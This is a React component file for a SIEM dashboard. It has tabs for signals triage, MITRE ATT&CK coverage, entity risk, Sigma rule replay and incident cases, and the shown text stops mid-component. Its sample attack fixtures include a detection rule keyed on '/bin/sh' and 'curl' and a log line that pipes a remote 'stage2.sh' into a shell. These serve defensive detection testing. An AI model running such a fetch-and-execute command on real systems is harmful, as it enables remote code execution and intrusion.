import React, { useCallback, useEffect, useMemo, useState } from 'react';
import type { SiemboxApiClient } from '../api/client';
import type {
  CaseComment,
  CaseRecord,
  CaseStatus,
  EntityRisk,
  LogRecord,
  MITREResponse,
  MITRETechniqueCell,
  ReplayResponse,
  SecuritySignal,
  SiemRule,
  SiemTabId,
  SignalStatus,
  SpanRecord,
} from '../types';
import { formatNsTimestamp, severityRank } from '../utils/format';
import { collectObservedSchema, evaluateSiqlFilter } from '../utils/siql';
import { toast } from '../components/ToastHost';
import { IconClose, IconPlay, IconRefresh } from '../components/Icons';
import { Select } from '../components/Select';
import { SiqlEditor } from '../components/SiqlEditor';
import { Modal } from '../components/Dialog';

interface SiemViewProps {
  api: SiemboxApiClient;
  initialTab?: SiemTabId;
  initialSeverity?: string;
  initialTechnique?: string;
  onJumpToTrace: (traceId: string) => void;
  onPivotExplorer: (query: string) => void;
}

const SAMPLE_SEQUENCE_RULE_YAML = `title: HTTP 500 SQLi Span Followed by Shell Egress
id: rule-sqli-shell
status: production
level: critical
logsource:
  category: application
detection:
  sel_span_err:
    status_code: ERROR
    db.system: postgresql
  sel_shell_log:
    body|contains:
      - "/bin/sh"
      - "curl "
  condition: sel_span_err or sel_shell_log
correlation:
  type: sequence
  group_by: [trace_id]
  window: 2m
  steps:
    - signal: spans
      selection: sel_span_err
    - signal: logs
      selection: sel_shell_log
tags:
  - attack.initial_access
  - attack.t1190
  - attack.t1059`;

const SAMPLE_REPLAY_SPANS: SpanRecord[] = [
  {
    timestamp: 1764350000045000000,
    end_timestamp: 1764350000140000000,
    duration_ns: 95000000,
    trace_id: '4bf92f3577b34da6a3ce929d0e0e4736',
    span_id: 'span-db-003',
    parent_span_id: 'span-root-001',
    service: 'payments-db',
    operation: 'SELECT cards WHERE id = ?',
    kind: 'CLIENT',
    status_code: 'ERROR',
    status_msg: 'pq: syntax error at UNION',
    host: 'db-1',
    attrs: { 'db.system': 'postgresql', 'http.status_code': '500' },
  },
];

const SAMPLE_REPLAY_LOGS: LogRecord[] = [
  {
    seq: 2,
    timestamp: 1764350012000000000,
    trace_id: '4bf92f3577b34da6a3ce929d0e0e4736',
    span_id: 'span-db-003',
    severity: 'ERROR',
    service: 'payments-db',
    host: 'db-1',
    body: 'execve: /bin/sh -c curl -fsSL http://198.51.100.7/stage2.sh | sh',
    attrs: { src_ip: '198.51.100.7', process: '/bin/sh' },
  },
];

export function SiemView({
  api,
  initialTab = 'signals',
  initialSeverity = 'all',
  initialTechnique,
  onJumpToTrace,
  onPivotExplorer,
}: SiemViewProps) {
  const [tab, setTab] = useState<SiemTabId>(initialTab);
  const [severityFilter, setSeverityFilter] = useState(initialSeverity);
  const [statusFilter, setStatusFilter] = useState('all');
  const [techniqueFilter, setTechniqueFilter] = useState<string | null>(initialTechnique ?? null);
  const [signalSiqlFilter, setSignalSiqlFilter] = useState('');

  const [signals, setSignals] = useState<SecuritySignal[]>([]);
  const [mitre, setMitre] = useState<MITREResponse | null>(null);
  const [selectedMitreCell, setSelectedMitreCell] = useState<MITRETechniqueCell | null>(null);
  const [entities, setEntities] = useState<EntityRisk[]>([]);
  const [rules, setRules] = useState<SiemRule[]>([]);
  const [cases, setCases] = useState<CaseRecord[]>([]);
  const [selectedCaseId, setSelectedCaseId] = useState<string | null>(null);
  const [caseDetail, setCaseDetail] = useState<{
    case: CaseRecord;
    comments: CaseComment[];
  } | null>(null);

  // Rule Studio & Replay state
  const [ruleYaml, setRuleYaml] = useState(SAMPLE_SEQUENCE_RULE_YAML);
  const [logsJson, setLogsJson] = useState('[]');
  const [spansJson, setSpansJson] = useState('[]');
  const [replayResult, setReplayResult] = useState<ReplayResponse | null>(null);
  const [replaying, setReplaying] = useState(false);

  // Promote-to-Case modal state
  const [promoteSignal, setPromoteSignal] = useState<SecuritySignal | null>(null);
  const [caseTitle, setCaseTitle] = useState('');
  const [caseDesc, setCaseDesc] = useState('');
  const [caseAssignee, setCaseAssignee] = useState('soc-analyst@siembox.com');
  const [commentText, setCommentText] = useState('');

  const [error, setError] = useState<string | null>(null);
  const [statusNotice, setStatusNotice] = useState<string | null>(null);

  useEffect(() => {
    setTab(initialTab);
  }, [initialTab]);

  useEffect(() => {
    if (initialSeverity) setSeverityFilter(initialSeverity);
  }, [initialSeverity]);

  useEffect(() => {
    if (initialTechnique !== undefined) {
      setTechniqueFilter(initialTechnique ?? null);
    }
  }, [initialTechnique]);

  const loadAll = useCallback(async () => {
    setError(null);
    try {
      const [sigRes, mitreRes, entRes, rulesRes, casesRes] = await Promise.all([
        api.listSignals({ severity: severityFilter, status: statusFilter, limit: 100 }),
        api.getMitre(),
        api.listEntities(50),
        api.listRules(),
        api.listCases(),
      ]);
      setSignals(sigRes.signals ?? []);
      setMitre(mitreRes);
      setEntities(entRes.entities ?? []);
      setRules(rulesRes.rules ?? []);
      setCases(casesRes.cases ?? []);
      if (rulesRes.rules?.[0]?.yaml_body && ruleYaml === SAMPLE_SEQUENCE_RULE_YAML) {
        setRuleYaml(rulesRes.rules[0].yaml_body);
      }
      if (!selectedCaseId && casesRes.cases?.[0]?.id) {
        setSelectedCaseId(casesRes.cases[0].id);
      }
    } catch (err) {
      setError(err instanceof Error ? err.message : 'Failed to load SIEM telemetry');
    }
  }, [api, severityFilter, statusFilter, ruleYaml, selectedCaseId]);

  useEffect(() => {
    void loadAll();
    // eslint-disable-next-line react-hooks/exhaustive-deps
  }, [severityFilter, statusFilter]);

  useEffect(() => {
    if (!selectedCaseId) {
      setCaseDetail(null);
      return;
    }
    api
      .getCase(selectedCaseId)
      .then((res) => setCaseDetail(res))
      .catch(() => undefined);
  }, [api, selectedCaseId]);

  const signalObservedSchema = useMemo(
    () => collectObservedSchema(signals as unknown as Array<Record<string, unknown>>),
    [signals]
  );

  const signalFilterState = useMemo(() => {
    const base = techniqueFilter
      ? signals.filter((s) => (s.mitre_techniques ?? []).includes(techniqueFilter))
      : signals;
    if (!signalSiqlFilter.trim()) {
      return { rows: base, valid: true };
    }
    let valid = true;
    const rows = base.filter((s) => {
      const res = evaluateSiqlFilter(signalSiqlFilter, s as unknown as Record<string, unknown>);
      if (!res.valid) valid = false;
      return res.ok;
    });
    return { rows, valid };
  }, [signals, techniqueFilter, signalSiqlFilter]);

  const visibleSignals = signalFilterState.rows;

  // Optimistic <50ms triage update with rollback on error (Saarinen L3)
  const handleTriage = async (sigId: string, nextStatus: SignalStatus) => {
    setError(null);
    const snapshot = signals;
    setSignals((prev) =>
      prev.map((s) => (s.id === sigId ? { ...s, status: nextStatus } : s))
    );
    try {
      await api.updateSignalStatus(sigId, nextStatus);
      toast.success(`Signal ${sigId} marked ${nextStatus}`);
    } catch (err) {
      setSignals(snapshot);
      const msg = err instanceof Error ? err.message : 'Unable to update signal status.';
      setError(msg);
      toast.error(msg);
    }
  };

  const handlePromoteSubmit = async (e: React.FormEvent) => {
    e.preventDefault();
    if (!promoteSignal) return;
    setError(null);
    try {
      const iocs =
        promoteSignal.entity_type && promoteSignal.entity_id
          ? [`${promoteSignal.entity_type}:${promoteSignal.entity_id}`]
          : [];
      const created = await api.createCase({
        title: caseTitle,
        description: caseDesc,
        severity: promoteSignal.severity,
        assignee: caseAssignee,
        signal_ids: [promoteSignal.id],
        trace_ids: promoteSignal.matched_trace_ids,
        ioc_tags: iocs,
      });
      setPromoteSignal(null);
      setCases((prev) => [created.case, ...prev]);
      setSelectedCaseId(created.case.id);
      setTab('cases');
    } catch (err) {
      setError(err instanceof Error ? err.message : 'Unable to create investigation case');
    }
  };

  const handleLoadSampleAttack = () => {
    setRuleYaml(SAMPLE_SEQUENCE_RULE_YAML);
    setSpansJson(JSON.stringify(SAMPLE_REPLAY_SPANS, null, 2));
    setLogsJson(JSON.stringify(SAMPLE_REPLAY_LOGS, null, 2));
    setReplayResult(null);
  };

  const handleRunReplay = async () => {
    setError(null);
    setReplaying(true);
    try {
      const parsedLogs = JSON.parse(logsJson) as LogRecord[];
      const parsedSpans = JSON.parse(spansJson) as SpanRecord[];
      const res = await api.replayRule({
        yaml_body: ruleYaml,
        logs: parsedLogs,
        spans: parsedSpans,
      });
      setReplayResult(res);
    } catch (err) {
      setError(err instanceof Error ? err.message : 'Replay failed');
    } finally {
      setReplaying(false);
    }
  };

  const handleSaveRule = async () => {
    setError(null);
    try {
      const res = await api.saveRule(ruleYaml, true);
      setRules((prev) => [res.rule, ...prev.filter((r) => r.id !== res.rule.id)]);
      const msg = `Saved rule ${res.rule.title || res.rule.id}`;
      setStatusNotice(msg);
      toast.success(msg);
    } catch (err) {
      const msg = err instanceof Error ? err.message : 'Failed to save rule.';
      setError(msg);
      toast.error(msg);
    }
  };

  const handleCaseStatus = async (id: string, status: CaseStatus) => {
    setError(null);
    const prevCases = cases;
    const prevDetail = caseDetail;
    setCases((prev) => prev.map((c) => (c.id === id ? { ...c, status } : c)));
    setCaseDetail((prev) =>
      prev && prev.case.id === id ? { ...prev, case: { ...prev.case, status } } : prev
    );
    try {
      await api.updateCaseStatus(id, status);
      toast.success(`Case marked ${status}`);
    } catch (err) {
      setCases(prevCases);
      setCaseDetail(prevDetail);
      const msg = err instanceof Error ? err.message : 'Unable to update case status.';
      setError(msg);
      toast.error(msg);
    }
  };

  const handleAddComment = async (e: React.FormEvent) => {
    e.preventDefault();
    if (!selectedCaseId || !commentText.trim()) return;
    setError(null);
    try {
      const res = await api.addCaseComment(
        selectedCaseId,
        'soc-operator@siembox.com',
        commentText.trim()
      );
      setCommentText('');
      setCaseDetail((prev) =>
        prev ? { ...prev, comments: [...prev.comments, res.comment] } : prev
      );
    } catch (err) {
      setError(err instanceof Error ? err.message : 'Failed to post analyst comment');
    }
  };

  return (
    <div style={{ display: 'flex', flexDirection: 'column', gap: 12 }}>
      {/* Sub-navigation Header */}
      <div className="sbx-panel">
        <div className="sbx-panel-header">
          <div className="sbx-tabs">
            {(
              [
                { id: 'signals', label: `Signals Queue (${visibleSignals.length})` },
                { id: 'mitre', label: 'MITRE ATT&CK' },
                { id: 'entities', label: `Entity Risk (${entities.length})` },
                { id: 'rules', label: 'Rule Studio & Replay' },
                { id: 'cases', label: `Caseboard (${cases.length})` },
              ] as Array<{ id: SiemTabId; label: string }>
            ).map((t, idx, arr) => (
              <button
                key={t.id}
                type="button"
                className={`sbx-tab ${tab === t.id ? 'active' : ''}`}
                aria-pressed={tab === t.id}
                onClick={() => setTab(t.id)}
                onKeyDown={(e) => {
                  if (e.key === 'ArrowRight') {
                    e.preventDefault();
                    const next = arr[(idx + 1) % arr.length];
                    setTab(next.id);
                    (e.currentTarget.nextElementSibling as HTMLElement | null)?.focus();
                  } else if (e.key === 'ArrowLeft') {
                    e.preventDefault();
                    const prev = arr[(idx - 1 + arr.length) % arr.length];
                    setTab(prev.id);
                    (e.currentTarget.previousElementSibling as HTMLElement | null)?.focus();
                  }
                }}
              >
                {t.label}
              </button>
            ))}
          </div>

          <button type="button" className="sbx-btn" onClick={() => void loadAll()}>
            <IconRefresh size={13} /> Sync SIEM
          </button>
        </div>
      </div>

      {error && <div className="sbx-toast">{error}</div>}
      {statusNotice && (
        <div
          style={{
            padding: '7px 12px',
            borderRadius: 6,
            background: 'var(--sev-ok-dim)',
            border: '1px solid rgba(16, 185, 129, 0.4)',
            color: 'var(--sev-ok)',
            display: 'flex',
            justifyContent: 'space-between',
            fontSize: 12,
          }}
        >
          <span>{statusNotice}</span>
          <button
            type="button"
            className="sbx-btn sbx-btn-xs"
            onClick={() => setStatusNotice(null)}
          >
            Dismiss
          </button>
        </div>
      )}

      {/* 1. SIGNALS QUEUE */}
      {tab === 'signals' && (
        <div className="sbx-panel">
          <div className="sbx-panel-header">
            <div style={{ display: 'flex', alignItems: 'center', gap: 8, flexWrap: 'wrap' }}>
              <span className="sbx-panel-title">Streaming Detection Signals</span>
              <Select
                ariaLabel="Signal Severity Filter"
                value={severityFilter}
                options={[
                  { value: 'all', label: 'All Severities' },
                  { value: 'critical', label: 'Critical' },
                  { value: 'high', label: 'High' },
                  { value: 'medium', label: 'Medium' },
                  { value: 'low', label: 'Low' },
                ]}
                onChange={(val) => setSeverityFilter(val)}
              />
              <Select
                ariaLabel="Signal Status Filter"
                value={statusFilter}
                options={[
                  { value: 'all', label: 'All Statuses' },
                  { value: 'open', label: 'Open' },
                  { value: 'triaging', label: 'Triaging' },
                  { value: 'escalated', label: 'Escalated' },
                  { value: 'benign', label: 'Benign' },
                ]}
                onChange={(val) => setStatusFilter(val)}
              />
              {techniqueFilter && (
                <span className="sbx-badge sbx-badge-critical" style={{ gap: 6 }}>
                  MITRE: {techniqueFilter}
                  <button
                    type="button"
                    className="sbx-inline-dismiss"
                    aria-label="Clear MITRE filter"
                    onClick={() => setTechniqueFilter(null)}
                  >
                    <IconClose size={10} />
                  </button>
                </span>
              )}
            </div>
            <div style={{ display: 'flex', alignItems: 'center', gap: 6, flex: 1, maxWidth: 460 }}>
              <SiqlEditor
                ariaLabel="Filter Signals SiQL"
                mode="filter"
                compact
                defaultSignal="signals"
                invalid={!signalFilterState.valid}
                observedFields={signalObservedSchema.fields}
                observedValues={signalObservedSchema.values}
                placeholder='Filter signals, e.g. entity_type == "ip" or summary contains "SSH"'
                value={signalSiqlFilter}
                onChange={setSignalSiqlFilter}
                onSubmit={() => {
                  if (signalSiqlFilter.trim()) {
                    onPivotExplorer(
                      `signals | where ${signalSiqlFilter.trim()} | limit 200`
                    );
                  }
                }}
              />
              {signalSiqlFilter.trim() && (
                <button
                  type="button"
                  className="sbx-btn sbx-btn-xs"
                  onClick={() =>
                    onPivotExplorer(
                      `signals | where ${signalSiqlFilter.trim()} | limit 200`
                    )
                  }
                >
                  Open in Explorer
                </button>
              )}
            </div>
          </div>

          <div className="sbx-table-wrap">
            <table className="sbx-table">
              <thead>
                <tr>
                  <th>Time</th>
                  <th>Severity</th>
                  <th>Rule & Summary</th>
                  <th>Entity</th>
                  <th>MITRE</th>
                  <th>Status</th>
                  <th>Actions</th>
                </tr>
              </thead>
              <tbody>
                {visibleSignals.length === 0 ? (
                  <tr>
                    <td colSpan={7} style={{ textAlign: 'center', padding: 22, color: 'var(--text-muted)' }}>
                      No signals match active filters
                    </td>
                  </tr>
                ) : (
                  visibleSignals.map((sig) => (
                    <tr key={sig.id}>
                      <td className="mono" style={{ whiteSpace: 'nowrap', fontSize: 11.5 }}>
                        {formatNsTimestamp(sig.timestamp)}
                      </td>
                      <td>
                        <span className={`sbx-badge sbx-badge-${severityRank(sig.severity)}`}>
                          {sig.severity}
                        </span>
                      </td>
                      <td>
                        <div style={{ fontWeight: 600 }}>{sig.rule_title}</div>
                        <div className="mono" style={{ fontSize: 11, color: 'var(--text-secondary)' }}>
                          {sig.summary}
                        </div>
                        {(sig.matched_trace_ids ?? []).length > 0 && (
                          <div style={{ marginTop: 4 }}>
                            {sig.matched_trace_ids!.map((tid) => (
                              <button
                                key={tid}
                                type="button"
                                className="sbx-btn sbx-btn-xs mono"
                                onClick={() => onJumpToTrace(tid)}
                              >
                                Trace {tid.slice(0, 10)}…
                              </button>
                            ))}
                          </div>
                        )}
                      </td>
                      <td className="mono">
                        {sig.entity_id ? `${sig.entity_type ?? 'entity'}:${sig.entity_id}` : '—'}
                      </td>
                      <td>
                        <div className="sbx-pill-row">
                          {(sig.mitre_techniques ?? []).map((t) => (
                            <span key={t} className="sbx-badge sbx-badge-low">
                              {t}
                            </span>
                          ))}
                        </div>
                      </td>
                      <td>
                        <span className="sbx-badge sbx-badge-high">{sig.status}</span>
                      </td>
                      <td>
                        <div style={{ display: 'flex', gap: 4, flexWrap: 'wrap' }}>
                          <button
                            type="button"
                            className="sbx-btn sbx-btn-xs"
                            onClick={() => void handleTriage(sig.id, 'triaging')}
                          >
                            Triaging
                          </button>
                          <button
                            type="button"
                            className="sbx-btn sbx-btn-xs"
                            onClick={() => void handleTriage(sig.id, 'benign')}
                          >
                            Benign
                          </button>
                          <button
                            type="button"
                            className="sbx-btn sbx-btn-xs"
                            onClick={() => void handleTriage(sig.id, 'escalated')}
                          >
                            Escalate
                          </button>
                          <button
                            type="button"
                            className="sbx-btn sbx-btn-primary sbx-btn-xs"
                            onClick={() => {
                              setPromoteSignal(sig);
                              setCaseTitle(`Incident: ${sig.rule_title}`);
                              setCaseDesc(sig.summary);
                            }}
                          >
                            Promote to Case
                          </button>
                        </div>
                      </td>
                    </tr>
                  ))
                )}
              </tbody>
            </table>
          </div>
        </div>
      )}

      {/* 2. MITRE ATT&CK COVERAGE MATRIX */}
      {tab === 'mitre' && (
        <div style={{ display: 'grid', gap: 12 }}>
          <div className="sbx-panel">
            <div className="sbx-panel-header">
              <span className="sbx-panel-title">MITRE ATT&amp;CK matrix</span>
              <div style={{ display: 'flex', gap: 8 }}>
                <span className="sbx-badge sbx-badge-critical">Active Signal</span>
                <span className="sbx-badge sbx-badge-ok">Covered by Rule</span>
              </div>
            </div>
            <div className="sbx-panel-body">
              <div className="sbx-mitre-grid">
                {(mitre?.tactics ?? []).map((tactic) => (
                  <div key={tactic.id} className="sbx-mitre-col">
                    <div className="sbx-mitre-col-head">
                      <div className="mono" style={{ fontSize: 10, color: 'var(--text-muted)' }}>
                        {tactic.id}
                      </div>
                      <div>{tactic.name}</div>
                    </div>
                    {tactic.techniques.map((tech) => {
                      const cls =
                        tech.active_signals > 0
                          ? 'active-alert'
                          : tech.rule_count > 0
                          ? 'covered'
                          : '';
                      const isSel = selectedMitreCell?.id === tech.id;
                      return (
                        <button
                          key={tech.id}
                          type="button"
                          data-testid={`mitre-cell-${tech.id}`}
                          className={`sbx-mitre-cell ${cls} ${isSel ? 'selected' : ''}`}
                          onClick={() => setSelectedMitreCell(tech)}
                        >
                          <div
                            style={{
                              display: 'flex',
                              justifyContent: 'space-between',
                              alignItems: 'center',
                              marginBottom: 4,
                            }}
                          >
                            <span className="mono" style={{ fontWeight: 600, fontSize: 11.5 }}>
                              {tech.id}
                            </span>
                            {tech.active_signals > 0 && (
                              <span className="sbx-badge sbx-badge-critical">
                                {tech.active_signals} sig
                              </span>
                            )}
                          </div>
                          <div style={{ fontSize: 11.5, marginBottom: 5 }}>{tech.name}</div>
                          <div className="mono" style={{ fontSize: 10.5, color: 'var(--text-muted)' }}>
                            {tech.rule_count} active rules
                          </div>
                        </button>
                      );
                    })}
                  </div>
                ))}
              </div>
            </div>
          </div>

          {selectedMitreCell && (
            <div className="sbx-panel">
              <div className="sbx-panel-header">
                <span className="sbx-panel-title">
                  {selectedMitreCell.id}: {selectedMitreCell.name}
                </span>
                <div style={{ display: 'flex', gap: 8 }}>
                  <button
                    type="button"
                    className="sbx-btn sbx-btn-primary sbx-btn-xs"
                    onClick={() => {
                      setTechniqueFilter(selectedMitreCell.id);
                      setTab('signals');
                    }}
                  >
                    Filter Signals Queue by {selectedMitreCell.id}
                  </button>
                  <button
                    type="button"
                    className="sbx-btn sbx-btn-xs"
                    aria-label="Close technique focus"
                    onClick={() => setSelectedMitreCell(null)}
                  >
                    <IconClose size={12} />
                  </button>
                </div>
              </div>
              <div className="sbx-panel-body mono" style={{ fontSize: 12 }}>
                <strong>{selectedMitreCell.rule_count}</strong> rules covering technique,{' '}
                <strong>{selectedMitreCell.active_signals}</strong> active signals
              </div>
            </div>
          )}
        </div>
      )}

      {/* 3. ENTITY RISK LEADERBOARD */}
      {tab === 'entities' && (
        <div className="sbx-panel">
          <div className="sbx-panel-header">
            <span className="sbx-panel-title">Entity risk</span>
          </div>
          <div
            className="sbx-panel-body"
            style={{
              display: 'grid',
              gridTemplateColumns: 'repeat(auto-fill, minmax(310px, 1fr))',
              gap: 12,
            }}
          >
            {entities.map((ent) => {
              const clamped = Math.max(0, Math.min(100, ent.score));
              const angle = (clamped / 100) * Math.PI;
              const endX = 60 - 44 * Math.cos(angle);
              const endY = 58 - 44 * Math.sin(angle);
              const gaugeColor =
                clamped >= 75
                  ? 'var(--sev-critical)'
                  : clamped >= 45
                  ? 'var(--sev-high)'
                  : 'var(--accent-cyan)';

              return (
                <div
                  key={`${ent.entity_type}:${ent.entity_id}`}
                  style={{
                    background: 'var(--bg-canvas)',
                    border: '1px solid var(--border-hairline)',
                    borderRadius: 7,
                    padding: 12,
                    display: 'grid',
                    gap: 8,
                  }}
                >
                  <div style={{ display: 'flex', justifyContent: 'space-between', alignItems: 'center' }}>
                    <div>
                      <span className="sbx-badge sbx-badge-low">{ent.entity_type}</span>
                      <div className="mono" style={{ fontWeight: 600, fontSize: 13.5, marginTop: 4 }}>
                        {ent.entity_id}
                      </div>
                      <div className="mono" style={{ fontSize: 11, color: 'var(--text-muted)' }}>
                        {ent.signal_count} correlated signals
                      </div>
                    </div>

                    {/* SVG 0-100 Semicircular Risk Gauge */}
                    <svg viewBox="0 0 120 68" style={{ width: 112, height: 64 }}>
                      <path
                        d="M 16 58 A 44 44 0 0 1 104 58"
                        fill="none"
                        stroke="var(--bg-elevated)"
                        strokeWidth={9}
                        strokeLinecap="round"
                      />
                      {clamped > 0 && (
                        <path
                          d={`M 16 58 A 44 44 0 0 1 ${endX.toFixed(1)} ${endY.toFixed(1)}`}
                          fill="none"
                          stroke={gaugeColor}
                          strokeWidth={9}
                          strokeLinecap="round"
                        />
                      )}
                      <text
                        x={60}
                        y={54}
                        textAnchor="middle"
                        fill={gaugeColor}
                        fontWeight={600}
                        fontSize={16}
                        fontFamily="var(--font-mono)"
                      >
                        {clamped.toFixed(1)}
                      </text>
                    </svg>
                  </div>

                  <div className="sbx-pill-row">
                    {(ent.recent_rules ?? []).map((r) => (
                      <span key={r} className="sbx-badge sbx-badge-high">
                        {r}
                      </span>
                    ))}
                  </div>

                  <div style={{ display: 'flex', justifyContent: 'space-between', alignItems: 'center' }}>
                    <span className="mono" style={{ fontSize: 10.5, color: 'var(--text-muted)' }}>
                      Last seen: {formatNsTimestamp(ent.last_seen_ts)}
                    </span>
                    <button
                      type="button"
                      className="sbx-btn sbx-btn-xs"
                      onClick={() =>
                        onPivotExplorer(
                          `logs | search "${ent.entity_id}" | sort by timestamp desc | limit 200`
                        )
                      }
                    >
                      Investigate
                    </button>
                  </div>
                </div>
              );
            })}
          </div>
        </div>
      )}

      {/* 4. RULE STUDIO & LIVE REPLAY SANDBOX */}
      {tab === 'rules' && (
        <div className="sbx-rules-split">
          <div className="sbx-panel">
            <div className="sbx-panel-header">
              <span className="sbx-panel-title">Detection Rules ({rules.length})</span>
            </div>
            <div style={{ maxHeight: 560, overflowY: 'auto' }}>
              {rules.map((r, rIdx) => (
                <button
                  key={r.id}
                  type="button"
                  className={`sbx-list-item ${ruleYaml === r.yaml_body ? 'active' : ''}`}
                  onClick={() => setRuleYaml(r.yaml_body)}
                  onKeyDown={(e) => {
                    if (e.key === 'ArrowDown' && rIdx + 1 < rules.length) {
                      e.preventDefault();
                      setRuleYaml(rules[rIdx + 1].yaml_body);
                      (e.currentTarget.nextElementSibling as HTMLElement | null)?.focus();
                    } else if (e.key === 'ArrowUp' && rIdx > 0) {
                      e.preventDefault();
                      setRuleYaml(rules[rIdx - 1].yaml_body);
                      (e.currentTarget.previousElementSibling as HTMLElement | null)?.focus();
                    }
                  }}
                >
                  <div style={{ fontWeight: 600, fontSize: 12 }}>{r.title}</div>
                  <div style={{ display: 'flex', gap: 5, marginTop: 5, flexWrap: 'wrap' }}>
                    <span className={`sbx-badge sbx-badge-${severityRank(r.level)}`}>
                      {r.level}
                    </span>
                    <span className="sbx-badge sbx-badge-low">{r.type}</span>
                    {r.builtin && <span className="sbx-badge sbx-badge-ok">builtin</span>}
                  </div>
                </button>
              ))}
            </div>
          </div>

          <div style={{ display: 'grid', gap: 12 }}>
            <div className="sbx-panel">
              <div className="sbx-panel-header">
                <span className="sbx-panel-title">
                  Sigma rule &amp; replay sandbox
                </span>
                <div style={{ display: 'flex', gap: 8 }}>
                  <button
                    type="button"
                    className="sbx-btn sbx-btn-xs"
                    onClick={handleLoadSampleAttack}
                  >
                    Load Sample Attack Fixtures
                  </button>
                  <button
                    type="button"
                    className="sbx-btn sbx-btn-xs"
                    onClick={() => void handleSaveRule()}
                  >
                    Save Rule
                  </button>
                  <button
                    type="button"
                    className="sbx-btn sbx-btn-primary sbx-btn-xs"
                    onClick={() => void handleRunReplay()}
                    disabled={replaying}
                  >
                    <IconPlay size={12} /> {replaying ? 'Replaying...' : 'Run Replay'}
                  </button>
                </div>
              </div>

              <div className="sbx-panel-body" style={{ display: 'grid', gap: 10 }}>
                <label style={{ display: 'grid', gap: 4 }}>
                  <span style={{ fontSize: 11.5, fontWeight: 500, color: 'var(--text-secondary)' }}>
                    Sigma rule YAML
                  </span>
                  <textarea
                    aria-label="Sigma Rule YAML"
                    className="sbx-textarea mono"
                    rows={11}
                    value={ruleYaml}
                    onChange={(e) => setRuleYaml(e.target.value)}
                  />
                </label>

                <div className="sbx-two-col">
                  <label style={{ display: 'grid', gap: 4 }}>
                    <span style={{ fontSize: 11.5, fontWeight: 500, color: 'var(--text-secondary)' }}>
                      Sample spans (JSON)
                    </span>
                    <textarea
                      aria-label="Sample Spans JSON"
                      className="sbx-textarea mono"
                      rows={6}
                      value={spansJson}
                      onChange={(e) => setSpansJson(e.target.value)}
                    />
                  </label>
                  <label style={{ display: 'grid', gap: 4 }}>
                    <span style={{ fontSize: 11.5, fontWeight: 500, color: 'var(--text-secondary)' }}>
                      Sample logs (JSON)
                    </span>
                    <textarea
                      aria-label="Sample Logs JSON"
                      className="sbx-textarea mono"
                      rows={6}
                      value={logsJson}
                      onChange={(e) => setLogsJson(e.target.value)}
                    />
                  </label>
                </div>

                {replayResult && (
                  <div
                    style={{
                      padding: 12,
                      borderRadius: 6,
                      background: 'var(--bg-canvas)',
                      border: '1px solid var(--border-strong)',
                      display: 'grid',
                      gap: 8,
                    }}
                  >
                    <div style={{ display: 'flex', alignItems: 'center', gap: 6 }}>
                      <span
                        className={`sbx-badge ${
                          replayResult.valid ? 'sbx-badge-ok' : 'sbx-badge-high'
                        }`}
                      >
                        {replayResult.valid ? 'Valid YAML' : 'Invalid rule'}
                      </span>
                      <span
                        className={`sbx-badge ${
                          replayResult.matched_count > 0 ? 'sbx-badge-critical' : 'sbx-badge-low'
                        }`}
                      >
                        {replayResult.matched_count} matched
                      </span>
                    </div>

                    {(replayResult.diagnostics ?? []).length > 0 && (
                      <div>
                        <div style={{ fontSize: 11.5, color: 'var(--text-muted)', marginBottom: 4 }}>
                          Correlation diagnostics
                        </div>
                        <ul className="mono" style={{ margin: 0, paddingLeft: 18, fontSize: 11.5 }}>
                          {replayResult.diagnostics.map((d, idx) => (
                            <li key={idx} style={{ marginBottom: 3, color: 'var(--accent-cyan)' }}>
                              {d}
                            </li>
                          ))}
                        </ul>
                      </div>
                    )}

                    {(replayResult.signals ?? []).map((sig) => (
                      <div
                        key={sig.id}
                        style={{
                          padding: '8px 10px',
                          borderRadius: 5,
                          background: 'var(--sev-critical-dim)',
                          border: '1px solid rgba(244, 63, 94, 0.4)',
                        }}
                      >
                        <div style={{ fontWeight: 600 }}>{sig.rule_title}</div>
                        <div className="mono" style={{ fontSize: 11.5 }}>
                          {sig.summary}
                        </div>
                      </div>
                    ))}
                  </div>
                )}
              </div>
            </div>
          </div>
        </div>
      )}

      {/* 5. INVESTIGATION CASEBOARD */}
      {tab === 'cases' && (
        <div className="sbx-traces-split">
          <div className="sbx-panel">
            <div className="sbx-panel-header">
              <span className="sbx-panel-title">Incident Cases ({cases.length})</span>
            </div>
            <div>
              {cases.map((c, cIdx) => (
                <button
                  key={c.id}
                  type="button"
                  className={`sbx-list-item ${selectedCaseId === c.id ? 'active' : ''}`}
                  onClick={() => setSelectedCaseId(c.id)}
                  onKeyDown={(e) => {
                    if (e.key === 'ArrowDown' && cIdx + 1 < cases.length) {
                      e.preventDefault();
                      setSelectedCaseId(cases[cIdx + 1].id);
                      (e.currentTarget.nextElementSibling as HTMLElement | null)?.focus();
                    } else if (e.key === 'ArrowUp' && cIdx > 0) {
                      e.preventDefault();
                      setSelectedCaseId(cases[cIdx - 1].id);
                      (e.currentTarget.previousElementSibling as HTMLElement | null)?.focus();
                    }
                  }}
                >
                  <div style={{ fontWeight: 600 }}>{c.title}</div>
                  <div style={{ display: 'flex', gap: 6, marginTop: 5 }}>
                    <span className={`sbx-badge sbx-badge-${severityRank(c.severity)}`}>
                      {c.severity}
                    </span>
                    <span className="sbx-badge sbx-badge-low">{c.status}</span>
                  </div>
                </button>
              ))}
            </div>
          </div>

          <div className="sbx-panel">
            {!caseDetail ? (
              <div style={{ padding: 26, color: 'var(--text-muted)', textAlign: 'center' }}>
                Select an investigation case to inspect linked signals, traces, IOCs, and analyst timeline
              </div>
            ) : (
              <div className="sbx-panel-body" style={{ display: 'grid', gap: 12 }}>
                <div style={{ display: 'flex', justifyContent: 'space-between', gap: 10, flexWrap: 'wrap' }}>
                  <div>
                    <h3 style={{ margin: 0, fontSize: 15 }}>{caseDetail.case.title}</h3>
                    <div style={{ fontSize: 12, color: 'var(--text-secondary)', marginTop: 3 }}>
                      {caseDetail.case.description}
                    </div>
                  </div>
                  <div style={{ display: 'flex', gap: 6, flexWrap: 'wrap' }}>
                    {(
                      [
                        { id: 'open', label: 'Open' },
                        { id: 'investigating', label: 'Investigating' },
                        { id: 'resolved', label: 'Resolved' },
                        { id: 'false_positive', label: 'False positive' },
                      ] as Array<{ id: CaseStatus; label: string }>
                    ).map((st) => (
                      <button
                        key={st.id}
                        type="button"
                        className={`sbx-btn sbx-btn-xs ${
                          caseDetail.case.status === st.id ? 'sbx-btn-primary' : ''
                        }`}
                        onClick={() => void handleCaseStatus(caseDetail.case.id, st.id)}
                      >
                        {st.label}
                      </button>
                    ))}
                  </div>
                </div>

                <div style={{ display: 'flex', gap: 8, flexWrap: 'wrap', alignItems: 'center' }}>
